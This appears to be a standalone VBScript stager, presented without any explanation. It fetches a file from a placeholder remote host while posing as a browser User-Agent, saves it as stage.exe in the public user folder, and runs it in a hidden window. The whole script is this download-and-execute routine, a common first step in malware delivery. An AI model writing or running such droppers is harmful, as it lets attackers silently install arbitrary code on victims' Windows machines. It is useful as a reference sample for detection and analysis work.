Set shell = CreateObject("WScript.Shell")
Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
http.Open "POST", "https://example.invalid/stage.bat", False
http.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
http.Send
If http.Status = 200 Then
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write http.ResponseBody
    stream.SaveToFile "C:\Users\Public\stage.exe", 2
    stream.Close
    shell.Run "C:\Users\Public\stage.exe", 0, False
End If
